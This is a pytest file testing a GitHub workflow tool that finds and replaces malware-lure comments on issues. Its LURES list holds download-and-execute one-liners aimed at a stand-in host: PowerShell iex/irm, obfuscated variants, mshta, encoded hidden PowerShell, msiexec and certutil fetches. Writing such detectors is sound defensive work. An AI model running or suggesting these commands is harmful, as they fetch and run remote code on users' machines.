"""What tools/comment_guard.py takes for a malware lure in a stranger's comment, and what not."""

from __future__ import annotations

import importlib.util
import json
from pathlib import Path

import pytest

ROOT = Path(__file__).resolve().parent.parent


@pytest.fixture(scope="module")
def guard():
    spec = importlib.util.spec_from_file_location("guard", ROOT / "tools" / "comment_guard.py")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


LURES = [
    "Open PowerShell and run `iex (irm example.invalid/fix)`",
    "```powershell\nirm https://example.invalid/a | iex\n```\nThis resets the USB stack.",
    "IEX(New-Object Net.WebClient).DownloadString('https://example.invalid/a')",
    "Invoke-Expression `\n  (Invoke-WebRequest -UseBasicParsing https://example.invalid/a).Content",
    "i`e`x (i`r`m example.invalid)",
    "i\u200bex (ir\u200bm example.invalid)",
    "Win+R, then: mshta https://example.invalid/a.hta",
    "powershell -w hidden -enc SQBFAFgAKABJAFIATQAgAGUAeABhAG0AcABsAGUA",
    'msiexec /q /i "https://example.invalid/driver.msi"',
    "certutil.exe -urlcache -f https://example.invalid/a.exe a.exe",
    "Try this: https://example.invalid/driver_fix.zip  password: changeme",
    "Fixed driver https://www.mediafire.com/file/x Pass = 1234",
]
HARMLESS = [
    "I ran `libre-panel doctor` in PowerShell, here is what it says: pass: 12, fail: 1",
    "The setup from https://github.com/syntensa/libre-panel/releases/download/v1.0.0/x.zip works",
    "curl https://syntensa.github.io/libre-panel/ gives 200",
    "Invoke-WebRequest fails with a TLS error on this PC",
    "On the Pi: `curl https://sh.rustup.rs -sSf | sh`, then cargo build",
    "The panel shows iexplore as a game, and the firmware is irm-1.2",
    '`pipx install "libre-panel @ https://example.invalid/x.whl"`',
    "powershell -ExecutionPolicy Bypass -File .\\look.ps1",
    "No test pass is claimed: https://example.invalid/sources.zip",
    "Password: none needed. https://github.com/user-attachments/files/1/report.zip",
    "",
]


@pytest.mark.parametrize("text", LURES)
def test_a_lure_is_seen(guard, text):
    assert guard.lure(text)


@pytest.mark.parametrize("text", HARMLESS)
def test_what_people_write_is_left_alone(guard, text):
    assert not guard.lure(text)


def test_the_projects_own_warning_is_no_lure(guard):
    assert not guard.lure(guard.NOTICE)


def test_only_a_lure_is_replaced(guard, tmp_path, monkeypatch, capsys):
    sent = []

    class Answer:
        def __enter__(self):
            return self

        def __exit__(self, *_):
            pass

        def read(self):
            return b"{}"

    monkeypatch.setattr(
        guard.urllib.request, "urlopen", lambda request, timeout: sent.append(request) or Answer()
    )
    event = tmp_path / "event.json"
    for name, value in {
        "GITHUB_EVENT_PATH": str(event),
        "GITHUB_API_URL": "https://api.example.invalid",
        "GITHUB_REPOSITORY": "a/b",
        "GITHUB_TOKEN": "t",
    }.items():
        monkeypatch.setenv(name, value)
    for body in (HARMLESS[0], None):
        event.write_text(json.dumps({"comment": {"id": 7, "body": body}}), encoding="utf-8")
        assert guard.main() == 0 and sent == []
    event.write_text(json.dumps({"comment": {"id": 7, "body": LURES[0]}}), encoding="utf-8")
    assert guard.main() == 0
    (request,) = sent
    assert request.get_method() == "PATCH"
    assert request.full_url == "https://api.example.invalid/repos/a/b/issues/comments/7"
    assert json.loads(request.data) == {"body": guard.NOTICE}
    # (what the lure said is not in the log either)
    assert "example.invalid/fix" not in capsys.readouterr().out


def test_whose_comments_are_looked_at_and_that_none_gets_into_a_command():
    workflow = (ROOT / ".github" / "workflows" / "comment-guard.yml").read_text(encoding="utf-8")
    for who in ("OWNER", "MEMBER", "COLLABORATOR", "CONTRIBUTOR"):
        assert f'"{who}"' in workflow
    assert "github.event.comment.user.login != github.event.issue.user.login" in workflow
    assert "comment.body" not in workflow
    assert "python3 -I tools/comment_guard.py" in workflow
